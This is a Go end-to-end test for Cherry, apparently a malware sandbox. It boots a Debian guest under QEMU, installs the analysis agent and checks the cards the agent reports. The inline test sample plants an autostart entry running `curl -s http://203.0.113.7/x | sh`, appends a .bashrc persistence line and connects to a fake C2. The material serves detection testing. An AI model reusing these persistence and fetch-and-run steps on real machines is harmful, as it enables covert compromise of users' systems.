// vm_test.go: Cherry against a REAL Linux guest. Nothing on the guest side
// is faked: a Debian 13 VM boots under QEMU/KVM, runs Cherry's own install
// command (the real agent, the real systemd service, the real CA trust),
// and the analyst drives it the way a person does: upload through the UI
// API, then log in on the VM's screen and start the sample by typing into
// the Screen tab (#15) in a real Chromium. The cards must come back from the
// guest's real /proc, TCP table, autostart files and file scanner. A URL run
// (#19) follows, opened by the agent in the guest user's default browser (a
// stand-in that records the URL, behind the real xdg-open). Twice: the agent installed by the install command the UI
// shows, and by the .deb package (#14, `sudo apt install ./...deb`).
//
// What is not real: libvirt. Cherry's VM manager (revert snapshot, start,
// stop) is the recording fake pngVM; the VM is started here by QEMU directly.
// Nor are the nftables capture rules: the guest's HTTP/DNS capture needs
// root and a bridge, and is covered by the proxy and DNS tests instead.
//
// Portable by construction: no root, no libvirt, no bridge, no host tools
// beyond qemu-system-x86_64 and Chromium. Networking is QEMU user mode:
//   - 10.0.2.100 is the guest's gateway; 10.0.2.100:<port> is the host's
//     127.0.0.1:<port>, which serves the cloud-init seed and the fake C2;
//   - the agent always talks to port 8000 (config.GuestPort), so the guest
//     API appears at 10.0.2.100:8000 through guestfwd. A guestfwd to a TCP
//     chardev carries only ONE connection, so each connection runs this test
//     binary as a relay (TestMain, "cherry-e2e-relay") instead.
//
// Opt-in (it downloads ~400 MB once and takes a few minutes):
//
//	CHERRY_VM_E2E=1 go test -run RealLinuxVM -v ./internal/e2e   (just e2e-vm)
//
// The image is pinned (date + SHA-512, older than the 7-day dependency
// cooldown) and cached in $XDG_CACHE_HOME/cherry-e2e. CHERRY_E2E_ARTIFACTS
// keeps Screen-tab screenshots and the guest's serial log.
package e2e

import (
	"archive/zip"
	"bytes"
	"context"
	"crypto/sha256"
	"crypto/sha512"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"hash"
	"io"
	"mime/multipart"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/chromedp/chromedp"

	"github.com/anubhavg-icpl/cherry/internal/analysis"
	"github.com/anubhavg-icpl/cherry/internal/capture"
	"github.com/anubhavg-icpl/cherry/internal/config"
	"github.com/anubhavg-icpl/cherry/internal/guestapi"
	"github.com/anubhavg-icpl/cherry/internal/session"
	"github.com/anubhavg-icpl/cherry/internal/vm"
	"github.com/anubhavg-icpl/cherry/internal/web"
)

// nfpmModule is `just package`'s pinned nfpm (justfile); keep them equal.
const nfpmModule = "github.com/goreleaser/nfpm/v2/cmd/nfpm@v2.48.0"

// The guest image. Bump both together, to a build at least 7 days old:
// https://cloud.debian.org/images/cloud/trixie/<build>/SHA512SUMS
const (
	vmImageBuild  = "20261123-2671"
	vmImageName   = "debian-13-genericcloud-amd64-" + vmImageBuild + ".qcow2"
	vmImageDir    = "https://cloud.debian.org/images/cloud/trixie/" + vmImageBuild + "/"
	vmImageSHA512 = "76488ba3bea2349cc595fedad7748b8ba98d6b36da398eaf2bbbae3db896ba1017d4ff41cd277926784cef2c1c11145a0d600f9b4afde9b8f174d698db0cda03"
	vmUser        = "debian" // the image's default user (cloud-init)
	vmPassword    = "cherry-e2e"
	// vmHostIP is the host as the guest sees it: QEMU's user-mode network
	// gateway (host=), and the guestfwd address of the guest API. Being the
	// gateway is what lets the .deb's "-host auto" find it, as on a real
	// Cherry network. Other ports on it reach the host's 127.0.0.1.
	vmHostIP = "10.0.2.100"
	// openedURLFile is where the guest's stand-in browser writes the URL it
	// was opened with (/tmp is a watched folder: agent FileRoots).
	openedURLFile = "/tmp/cherry-opened-url"
	// The sample's C2, relayed to a host listener. Not on vmHostIP: the
	// agent leaves connections to the Cherry host out (its own traffic).
	vmC2IP, vmC2Port = "10.0.2.200", 4444
)

// TestMain doubles as the guestfwd relay: QEMU runs `<this binary>
// cherry-e2e-relay <host:port>` once per guest connection, the guest's side
// on stdin/stdout. Arguments, not an environment variable: QEMU splits the
// cmd: string on spaces itself and runs no shell.
func TestMain(m *testing.M) {
	if len(os.Args) == 3 && os.Args[1] == "cherry-e2e-relay" {
		addr := os.Args[2]
		c, err := net.Dial("tcp", addr)
		if err != nil {
			os.Exit(1)
		}
		go func() { io.Copy(c, os.Stdin); c.(*net.TCPConn).CloseWrite() }()
		io.Copy(os.Stdout, c)
		os.Exit(0)
	}
	os.Exit(m.Run())
}

// vmImage is the genericcloud image (QEMU's virtio devices only).
func vmImage(t *testing.T) string { return cachedImage(t, vmImageName, vmImageSHA512) }

// cachedImage returns the cached, verified image name from the pinned
// Debian build, downloading it once.
func cachedImage(t *testing.T, name, sum string) string {
	return cachedDownload(t, vmImageDir+name, name, sum, sha512.New)
}

// xdgUtilsDeb is Debian trixie's xdg-utils (no Depends), pinned: the guest
// gets it with dpkg -i, as an apt update over QEMU's user network takes
// minutes and ties the test to the mirrors' state.
func xdgUtilsDeb(t *testing.T) string {
	return cachedDownload(t, "https://deb.debian.org/debian/pool/main/x/xdg-utils/xdg-utils_1.2.1-2_all.deb",
		"xdg-utils_1.2.1-2_all.deb", "01dd31db093f1e810824519200112ec3fd447ba0341f7213244525eaa289355e", sha256.New)
}

// cachedDownload returns the cached file name, verified against sum (hex of
// newHash), downloading it from url once.
func cachedDownload(t *testing.T, url, name, sum string, newHash func() hash.Hash) string {
	dir := os.Getenv("XDG_CACHE_HOME")
	if dir == "" {
		home, _ := os.UserHomeDir()
		dir = filepath.Join(home, ".cache")
	}
	dir = filepath.Join(dir, "cherry-e2e")
	img := filepath.Join(dir, name)
	verify := func(p string) error {
		f, err := os.Open(p)
		if err != nil {
			return err
		}
		defer f.Close()
		h := newHash()
		if _, err := io.Copy(h, f); err != nil {
			return err
		}
		if got := hex.EncodeToString(h.Sum(nil)); got != sum {
			return fmt.Errorf("%s: checksum %s, want %s", p, got, sum)
		}
		return nil
	}
	if verify(img) == nil {
		return img
	}
	os.MkdirAll(dir, 0o755)
	t.Logf("downloading %s (once)", url)
	res, err := http.Get(url)
	if err != nil {
		t.Fatalf("download guest image: %v", err)
	}
	defer res.Body.Close()
	if res.StatusCode != 200 {
		t.Fatalf("download guest image: %s", res.Status)
	}
	part := img + ".part"
	f, err := os.Create(part)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := io.Copy(f, res.Body); err != nil {
		f.Close()
		t.Fatalf("download guest image: %v", err)
	}
	f.Close()
	if err := verify(part); err != nil {
		os.Remove(part)
		t.Fatal(err)
	}
	if err := os.Rename(part, img); err != nil {
		t.Fatal(err)
	}
	return img
}

func TestRealLinuxVMEndToEnd(t *testing.T) {
	if os.Getenv("CHERRY_VM_E2E") == "" {
		t.Skip("set CHERRY_VM_E2E=1 to boot a real Debian guest (downloads ~400 MB once)")
	}
	qemu, err := exec.LookPath("qemu-system-x86_64")
	if err != nil {
		t.Fatal("CHERRY_VM_E2E needs qemu-system-x86_64")
	}
	if f, err := os.OpenFile("/dev/kvm", os.O_RDWR, 0); err != nil {
		t.Fatalf("CHERRY_VM_E2E needs a usable /dev/kvm: %v", err)
	} else {
		f.Close()
	}
	browser := findBrowser()
	if browser == "" {
		t.Fatal("CHERRY_VM_E2E needs Chromium or Chrome")
	}
	img := vmImage(t)
	for _, mode := range []string{"install-command", "deb-package"} {
		t.Run(mode, func(t *testing.T) { realVMRun(t, qemu, browser, img, mode) })
	}
}

func realVMRun(t *testing.T, qemu, browser, img, mode string) {
	artifacts := os.Getenv("CHERRY_E2E_ARTIFACTS")
	if artifacts != "" {
		artifacts = filepath.Join(artifacts, mode)
	}
	repo, _ := filepath.Abs("../..")
	work := t.TempDir()
	ctx, cancel := context.WithTimeout(context.Background(), 15*time.Minute)
	defer cancel()

	// ---- the guest agent, built from this tree like `just build` ----
	cfg := config.Config{Root: filepath.Join(work, "root")}
	os.MkdirAll(cfg.SessionsDir(), 0o755)
	os.MkdirAll(filepath.Dir(cfg.AgentLinux()), 0o755)
	build := exec.Command("go", "build", "-trimpath", "-o", cfg.AgentLinux(), "./cmd/cherry-agent")
	build.Dir, build.Env = repo, append(os.Environ(), "GOOS=linux", "GOARCH=amd64", "CGO_ENABLED=0")
	if out, err := build.CombinedOutput(); err != nil {
		t.Fatalf("build agent: %v\n%s", err, out)
	}

	// ---- host stack, wired like cmd/cherry ----
	store := session.NewStore(cfg.SessionsDir())
	ca, err := capture.LoadOrCreateCA(cfg.CADir())
	if err != nil {
		t.Fatal(err)
	}
	enr, err := analysis.NewEnricher(filepath.Join(repo, "db", "GeoLite2-Country.mmdb"),
		filepath.Join(repo, "db", "countries.json"), filepath.Join(repo, "db", "msft-public-ips.csv"))
	if err != nil {
		t.Fatal(err)
	}
	defer enr.Close()
	var polls atomic.Int64        // the installed agent's /currentsession polls
	var agentFetches atomic.Int64 // GET /agent-linux: the install command's download
	gapi := (&guestapi.Server{Store: store, AgentExe: cfg.AgentExe(), AgentLinux: cfg.AgentLinux(),
		SampleZip: cfg.CurrentZip(), RunURL: cfg.CurrentURL(), CACert: ca.CertDER(),
		InstallCommand: vm.InstallCommand, DropsDir: cfg.DropsDir, Logf: t.Logf}).Handler()
	guestSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if strings.HasPrefix(r.URL.Path, "/currentsession") {
			polls.Add(1)
		} else {
			if r.URL.Path == "/agent-linux" {
				agentFetches.Add(1)
			}
			t.Logf("guest -> %s %s", r.Method, r.URL.Path) // what the real agent did, for failures
		}
		gapi.ServeHTTP(w, r)
	}))
	defer guestSrv.Close()

	// The C2 the sample phones (guest vmC2IP:vmC2Port): holds connections open.
	c2, _ := net.Listen("tcp", "127.0.0.1:0")
	defer c2.Close()
	go func() {
		for {
			c, err := c2.Accept()
			if err != nil {
				return
			}
			go func() { defer c.Close(); <-ctx.Done() }()
		}
	}()

	// ---- cloud-init seed (NoCloud over HTTP): a password for the console
	// login, and the analyst's install step, run as that user like the docs say.
	// The package, built like `just package` (pinned nfpm) from a copy of
	// the files nfpm.yaml names, so the checkout's bin/ is left alone.
	var deb []byte
	if mode == "deb-package" {
		tree := filepath.Join(work, "pkg")
		for _, f := range []string{"packaging/nfpm.yaml", "packaging/scripts/postinstall.sh", "packaging/scripts/preremove.sh",
			"LICENSE-MIT", "LICENSE-APACHE", "NOTICE"} {
			b, err := os.ReadFile(filepath.Join(repo, f))
			if err != nil {
				t.Fatal(err)
			}
			os.MkdirAll(filepath.Dir(filepath.Join(tree, f)), 0o755)
			os.WriteFile(filepath.Join(tree, f), b, 0o755)
		}
		b, _ := os.ReadFile(cfg.AgentLinux())
		os.MkdirAll(filepath.Join(tree, "bin"), 0o755)
		os.WriteFile(filepath.Join(tree, "bin", "cherry-agent-linux"), b, 0o755)
		nfpm := exec.Command("go", "run", nfpmModule, "package", "-f", "packaging/nfpm.yaml", "-p", "deb", "-t", "out/")
		nfpm.Dir, nfpm.Env = tree, append(os.Environ(), "CHERRY_VERSION=0.1.0")
		os.MkdirAll(filepath.Join(tree, "out"), 0o755)
		if out, err := nfpm.CombinedOutput(); err != nil {
			t.Fatalf("nfpm: %v\n%s", err, out)
		}
		if deb, err = os.ReadFile(filepath.Join(tree, "out", "cherry-agent_0.1.0-1_amd64.deb")); err != nil {
			t.Fatal(err)
		}
	}
	// The analyst's install step, run as the image's user like the docs say:
	// the command the UI shows, or the package from GETSTARTED.
	install := vm.InstallCommand("linux-deb", vmHostIP)
	if mode == "deb-package" {
		install = "cd /tmp && (curl -fsSo cherry-agent_0.1.0-1_amd64.deb http://" + vmHostIP + ":SEEDPORT/agent.deb || " +
			"wget -qO cherry-agent_0.1.0-1_amd64.deb http://" + vmHostIP + ":SEEDPORT/agent.deb) && " +
			"sudo DEBIAN_FRONTEND=noninteractive apt-get install -y ./cherry-agent_0.1.0-1_amd64.deb"
	}
	// The agent's journal goes to the serial console, which failures print.
	runcmd := func(seedPort int) string {
		seedURL := "http://" + vmHostIP + ":" + strconv.Itoa(seedPort)
		b, _ := json.Marshal([][]string{
			{"sh", "-c", "(curl -fsSo /tmp/xdg-utils.deb " + seedURL + "/xdg-utils.deb || wget -qO /tmp/xdg-utils.deb " + seedURL + "/xdg-utils.deb) && dpkg -i /tmp/xdg-utils.deb"},
			{"su", "-", vmUser, "-c", strings.ReplaceAll(install, "SEEDPORT", strconv.Itoa(seedPort))},
			{"sh", "-c", "nohup journalctl -f -u cherry-agent -o short-monotonic > /dev/ttyS0 2>&1 &"}})
		return string(b)
	}
	xdgDeb := xdgUtilsDeb(t)
	var userData string
	seed := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch strings.TrimPrefix(r.URL.Path, "/") {
		case "user-data":
			io.WriteString(w, userData)
		case "agent.deb":
			w.Write(deb)
		case "xdg-utils.deb":
			http.ServeFile(w, r, xdgDeb)
		case "meta-data":
			io.WriteString(w, "instance-id: cherry-e2e\nlocal-hostname: cherry-e2e\n")
		case "vendor-data", "network-config":
			io.WriteString(w, "")
		default:
			http.NotFound(w, r)
		}
	}))
	defer seed.Close()
	seedPort := seed.Listener.Addr().(*net.TCPAddr).Port
	// cloud-config is YAML, and JSON is YAML: built as JSON, nothing to escape.
	// The guest gets xdg-utils (dpkg -i, before the install step) and a
	// stand-in default web browser (the image
	// has none) that writes the URL it is given to openedURLFile, so a URL
	// run proves the agent's real launch path: xdg-open as the logged-in
	// user, inside their session (agent openBrowserLinux, desktopEnv).
	var cmds any
	json.Unmarshal([]byte(runcmd(seedPort)), &cmds)
	cc, _ := json.Marshal(map[string]any{
		"password": vmPassword, "chpasswd": map[string]any{"expire": false},
		"write_files": []map[string]string{
			{"path": "/usr/local/bin/cherry-test-browser", "permissions": "0755",
				"content": "#!/bin/sh\nprintf '%s\\n' \"$1\" > " + openedURLFile + "\n"},
			{"path": "/usr/share/applications/cherry-test-browser.desktop", "content": "[Desktop Entry]\nType=Application\n" +
				"Name=Cherry test browser\nExec=/usr/local/bin/cherry-test-browser %u\nMimeType=x-scheme-handler/http;x-scheme-handler/https;\n"},
			{"path": "/etc/xdg/mimeapps.list", "content": "[Default Applications]\n" +
				"x-scheme-handler/http=cherry-test-browser.desktop\nx-scheme-handler/https=cherry-test-browser.desktop\n"},
		},
		"runcmd": cmds,
	})
	userData = "#cloud-config\n" + string(cc) + "\n"

	// ---- the VM ----
	disk := filepath.Join(work, "guest.qcow2")
	if out, err := exec.Command("qemu-img", "create", "-q", "-f", "qcow2", "-F", "qcow2", "-b", img, disk, "8G").CombinedOutput(); err != nil {
		t.Fatalf("qemu-img: %v\n%s", err, out)
	}
	self, _ := os.Executable()
	ln, _ := net.Listen("tcp", "127.0.0.1:0")
	vncPort := ln.Addr().(*net.TCPAddr).Port
	ln.Close()
	serial := filepath.Join(work, "serial.log")
	q := exec.CommandContext(ctx, qemu,
		"-machine", "q35,accel=kvm", "-cpu", "host", "-m", "1024", "-smp", "2", "-name", "cherry-e2e",
		"-drive", "file="+disk+",if=virtio",
		"-netdev", "user,id=n0,net=10.0.2.0/24,host="+vmHostIP+
			",guestfwd=tcp:"+vmHostIP+":"+strconv.Itoa(config.GuestPort)+"-cmd:"+self+" cherry-e2e-relay "+guestSrv.Listener.Addr().String()+
			",guestfwd=tcp:"+vmC2IP+":"+strconv.Itoa(vmC2Port)+"-cmd:"+self+" cherry-e2e-relay "+c2.Addr().String(),
		"-device", "virtio-net-pci,netdev=n0",
		"-smbios", "type=1,serial=ds=nocloud;s=http://"+vmHostIP+":"+strconv.Itoa(seedPort)+"/",
		"-vga", "std", "-display", "none", "-vnc", "127.0.0.1:"+strconv.Itoa(vncPort-5900),
		"-serial", "file:"+serial)
	q.Stderr = os.Stderr
	if err := q.Start(); err != nil {
		t.Fatal(err)
	}
	defer func() {
		q.Process.Kill()
		q.Wait()
		if artifacts != "" {
			b, _ := os.ReadFile(serial)
			os.MkdirAll(artifacts, 0o755)
			os.WriteFile(filepath.Join(artifacts, "vm-serial.log"), b, 0o644)
		}
	}()
	tail := func() string {
		b, _ := os.ReadFile(serial)
		if len(b) > 3000 {
			b = b[len(b)-3000:]
		}
		return string(b)
	}

	// ---- the UI, with the Screen tab bridged to the VM's display ----
	fvm := &pngVM{}
	ui := web.New(web.Deps{Cfg: cfg, Store: store, VM: fvm, Builder: enr, InstallCommand: vm.InstallCommand,
		Logf: t.Logf, VNCAddr: net.JoinHostPort("127.0.0.1", strconv.Itoa(vncPort))})
	defer ui.Close()
	uiSrv := httptest.NewServer(ui)
	defer uiSrv.Close()

	// The agent is installed and polling: cloud-init ran the install command.
	waitForLong(t, 8*time.Minute, "the installed agent to poll the guest API", func() bool { return polls.Load() >= 3 }, tail)
	t.Logf("agent installed and polling after %d polls", polls.Load())
	if n := agentFetches.Load(); (mode == "deb-package") != (n == 0) {
		t.Fatalf("%s: the guest downloaded /agent-linux %d times", mode, n)
	}

	// ---- analyst: log in on the VM screen through the Screen tab, as the
	// docs say to before a run: on Linux the process tree is rooted at the
	// user's session (agent linuxTreeRoot), so before a login there is none.
	// Only unshifted characters: the page sends what the browser reports,
	// and chromedp types without pressing Shift.
	actx, acancel := chromedp.NewExecAllocator(ctx, browserOpts(t, browser)...)
	defer acancel()
	bctx, bcancel := chromedp.NewContext(actx, chromedp.WithLogf(t.Logf))
	defer bcancel()
	shot := func(name string) {
		if artifacts == "" {
			return
		}
		if buf, err := chromedp.Run(bctx, chromedp.Screenshot(chromedp.ID("vnc"))); err == nil {
			os.MkdirAll(artifacts, 0o755)
			os.WriteFile(filepath.Join(artifacts, name+".png"), buf, 0o644)
		}
	}
	if err := chromedp.Do(bctx, chromedp.Navigate(uiSrv.URL), chromedp.Click(chromedp.CSS(`[data-tab="screen"]`)),
		chromedp.Poll[chromedp.Void](`document.getElementById("vnc-status").textContent === "Connected: QEMU (cherry-e2e)"`,
			chromedp.WithPollingTimeout(30*time.Second))); err != nil {
		t.Fatalf("Screen tab: %v", err)
	}
	shot("vm-1-console")
	typeLine := func(s string, settle time.Duration) {
		if err := chromedp.Do(bctx, chromedp.SendKeys(chromedp.ID("vnc"), s+"\r")); err != nil {
			t.Fatalf("type %q: %v", s, err)
		}
		time.Sleep(settle)
	}
	typeLine("", 2*time.Second) // a fresh login prompt
	typeLine(vmUser, 2*time.Second)
	typeLine(vmPassword, 5*time.Second)

	// ---- analyst: upload the sample through the UI API ----
	marker := "cherrye2e" + strconv.Itoa(int(time.Now().Unix()%100000))
	autostart := "/home/" + vmUser + "/.config/autostart/updater.desktop"
	desktopEntry := "[Desktop Entry]\nType=Application\nName=updater\nExec=/bin/sh -c 'curl -s http://203.0.113.7/x | sh'\n"
	script := "#!/bin/sh\n" +
		"mkdir -p \"$HOME/.config/autostart\"\n" +
		"printf '%s' \"" + desktopEntry + "\" > \"$HOME/.config/autostart/updater.desktop\"\n" +
		"echo \"$HOME/.cache/updater &\" >> \"$HOME/.bashrc\"\n" +
		"exec python3 -c 'import socket,time; s=socket.create_connection((\"" + vmC2IP + "\", " + strconv.Itoa(vmC2Port) + ")); time.sleep(600)' \"$1\"\n"
	var zb bytes.Buffer
	zw := zip.NewWriter(&zb)
	w, _ := zw.Create("dropper.sh")
	w.Write([]byte(script))
	// A real ELF beside the script, never run: the host's static analysis of
	// the submitted files gets a binary to read (the agent, built above).
	if elf, err := os.ReadFile(cfg.AgentLinux()); err == nil {
		w, _ = zw.Create("updater")
		w.Write(elf)
	}
	zw.Close()
	var mp bytes.Buffer
	mw := multipart.NewWriter(&mp)
	mw.WriteField("os", "linux-deb")
	mw.WriteField("duration", "0")
	fw, _ := mw.CreateFormFile("sample", "sample.zip")
	fw.Write(zb.Bytes())
	mw.Close()
	var run struct{ Session string }
	decode(t, must(http.Post(uiSrv.URL+"/api/run", mw.FormDataContentType(), &mp)), &run)
	if run.Session == "" {
		t.Fatal("no session")
	}
	waitForLong(t, 60*time.Second, "the agent's session start", func() bool { return hasType(store, run.Session, "proctree") }, tail)
	time.Sleep(3 * time.Second) // the file scanner's baseline (FileEvery)

	// ---- analyst: run the extracted sample from the same console ----
	typeLine("sh Desktop/temp/dropper.sh "+marker, 3*time.Second)
	shot("vm-2-sample-started")

	// ---- the cards come back from the real guest ----
	var v analysis.View
	viewURL := uiSrv.URL + "/api/sessions/" + run.Session + "/view"
	field := func(c analysis.Card, k string) string {
		for _, f := range c.Detail {
			if f.Key == k {
				return f.Value
			}
		}
		return ""
	}
	find := func(cards []analysis.Card, pred func(analysis.Card) bool) *analysis.Card {
		for i := range cards {
			if pred(cards[i]) {
				return &cards[i]
			}
		}
		return nil
	}
	var proc, reg, file, conn *analysis.Card
	waitForLong(t, 90*time.Second, "process, autostart, file and connection cards", func() bool {
		r, err := http.Get(viewURL)
		if err != nil {
			return false
		}
		defer r.Body.Close()
		v = analysis.View{}
		if json.NewDecoder(r.Body).Decode(&v) != nil {
			return false
		}
		proc = find(v.Proc, func(c analysis.Card) bool { return strings.Contains(c.Summary, marker) })
		reg = find(v.Reg, func(c analysis.Card) bool { return field(c, "File") == autostart })
		file = find(v.File, func(c analysis.Card) bool { return field(c, "Path") == autostart && c.Download != "" })
		conn = find(v.Net, func(c analysis.Card) bool {
			return strings.Contains(c.Summary, "RemoteAddress: "+vmC2IP) && strings.Contains(c.Summary, "RemotePort: "+strconv.Itoa(vmC2Port))
		})
		return proc != nil && reg != nil && file != nil && conn != nil
	}, func() string {
		shot("vm-3-timeout")
		return fmt.Sprintf("proc %v reg %v file %v net %v; %d proc, %d reg, %d file, %d net cards\n%s",
			proc != nil, reg != nil, file != nil, conn != nil, len(v.Proc), len(v.Reg), len(v.File), len(v.Net), tail())
	})
	if got := body(t, uiSrv.URL+"/api/sessions/"+run.Session+"/drops/"+file.Download); got != desktopEntry {
		t.Errorf("dropped autostart file downloaded as %q, want %q", got, desktopEntry)
	}
	if len(reg.Tags) == 0 || !strings.HasPrefix(reg.Tags[0].ID, "T1547") {
		t.Errorf("autostart card tags: %+v", reg.Tags)
	}
	if v.Verdict.Level == "" || v.Verdict.Level == "none" {
		t.Errorf("verdict after autostart persistence: %+v", v.Verdict)
	}
	shot("vm-3-done")
	if mode == "install-command" {
		readmeShots(t, bctx, os.Getenv("CHERRY_README_SHOTS"))
	}
	t.Logf("real guest: %d process, %d autostart, %d file, %d connection cards; verdict %s",
		len(v.Proc), len(v.Reg), len(v.File), len(v.Net), v.Verdict.Level)
	must(http.Post(uiSrv.URL+"/api/stop", "application/json", strings.NewReader(`{"os":"linux-deb"}`)))

	// ---- a URL run (#19): the agent leaves the shortcut and opens the URL
	// in the user's default browser, the stand-in that writes openedURLFile;
	// the file scanner reports both. ----
	var mp2 bytes.Buffer
	mw2 := multipart.NewWriter(&mp2)
	mw2.WriteField("os", "linux-deb")
	mw2.WriteField("duration", "0")
	mw2.WriteField("url", "https://phish.example/login")
	mw2.Close()
	var run2 struct{ Session string }
	decode(t, must(http.Post(uiSrv.URL+"/api/run", mw2.FormDataContentType(), &mp2)), &run2)
	shortcut := "/home/" + vmUser + "/Desktop/temp/submitted-url.desktop"
	waitForLong(t, 60*time.Second, "the URL run's shortcut and the URL opened in the default browser", func() bool {
		r, err := http.Get(uiSrv.URL + "/api/sessions/" + run2.Session + "/view")
		if err != nil {
			return false
		}
		defer r.Body.Close()
		var v2 analysis.View
		if json.NewDecoder(r.Body).Decode(&v2) != nil {
			return false
		}
		c := find(v2.File, func(c analysis.Card) bool { return field(c, "Path") == shortcut && c.Download != "" })
		o := find(v2.File, func(c analysis.Card) bool { return field(c, "Path") == openedURLFile && c.Download != "" })
		return c != nil && strings.Contains(body(t, uiSrv.URL+"/api/sessions/"+run2.Session+"/drops/"+c.Download), "URL=https://phish.example/login\n") &&
			o != nil && body(t, uiSrv.URL+"/api/sessions/"+run2.Session+"/drops/"+o.Download) == "https://phish.example/login\n"
	}, tail)
	must(http.Post(uiSrv.URL+"/api/stop", "application/json", strings.NewReader(`{"os":"linux-deb"}`)))
}

// waitForLong is waitFor with a diagnostic (the guest's serial console, the
// cards seen) in the failure message.
func waitForLong(t *testing.T, d time.Duration, what string, ok func() bool, diag func() string) {
	t.Helper()
	deadline := time.Now().Add(d)
	for !ok() {
		if time.Now().After(deadline) {
			t.Fatalf("timed out waiting for %s\n%s", what, diag())
		}
		time.Sleep(time.Second)
	}
}

// readmeShots takes the README's screenshots (docs/screenshots) from this
// run, so they show a real guest's cards and not mock data: with
// CHERRY_README_SHOTS=<dir> it opens each tab of the live session and
// captures the viewport. A tab the UI does not have is skipped. Off by
// default; failures only log, the run's own assertions already passed.
func readmeShots(t *testing.T, bctx context.Context, dir string) {
	if dir == "" {
		return
	}
	os.MkdirAll(dir, 0o755)
	if err := chromedp.Do(bctx, chromedp.EmulateViewport(1440, 900)); err != nil {
		t.Logf("readme shots: viewport: %v", err)
	}
	for _, tab := range []string{"run", "activity", "tree", "matrix", "iocs", "screen"} {
		sel := `[data-tab="` + tab + `"]`
		if n, err := chromedp.Run(bctx, chromedp.Evaluate[int](`document.querySelectorAll('`+sel+`').length`)); err != nil || n == 0 {
			continue
		}
		if err := chromedp.Do(bctx, chromedp.Click(chromedp.CSS(sel)), chromedp.Sleep(3*time.Second)); err != nil {
			t.Logf("readme shots: open %s: %v", tab, err)
			continue
		}
		buf, err := chromedp.Run(bctx, chromedp.CaptureScreenshot())
		if err != nil {
			t.Logf("readme shots: %s: %v", tab, err)
			continue
		}
		os.WriteFile(filepath.Join(dir, tab+".png"), buf, 0o644)
	}
	// The static analysis of the zip's ELF lives in its card's Details.
	open := `(() => { for (const a of document.querySelectorAll("article.card")) {
	  if (a.querySelector(".meta b")?.textContent === "Submitted file" && a.textContent.includes("updater")) {
	    a.querySelector(".btns button").click(); return 1 } } return 0 })()`
	if err := chromedp.Do(bctx, chromedp.Click(chromedp.CSS(`[data-tab="activity"]`)), chromedp.Sleep(2*time.Second)); err == nil {
		if n, err := chromedp.Run(bctx, chromedp.Evaluate[int](open)); err == nil && n == 1 {
			time.Sleep(time.Second)
			if buf, err := chromedp.Run(bctx, chromedp.CaptureScreenshot()); err == nil {
				os.WriteFile(filepath.Join(dir, "static.png"), buf, 0o644)
			}
			chromedp.Do(bctx, chromedp.Click(chromedp.ID("modal-close")))
		} else {
			t.Logf("readme shots: no Submitted file card for the ELF (%d, %v)", n, err)
		}
	}
}
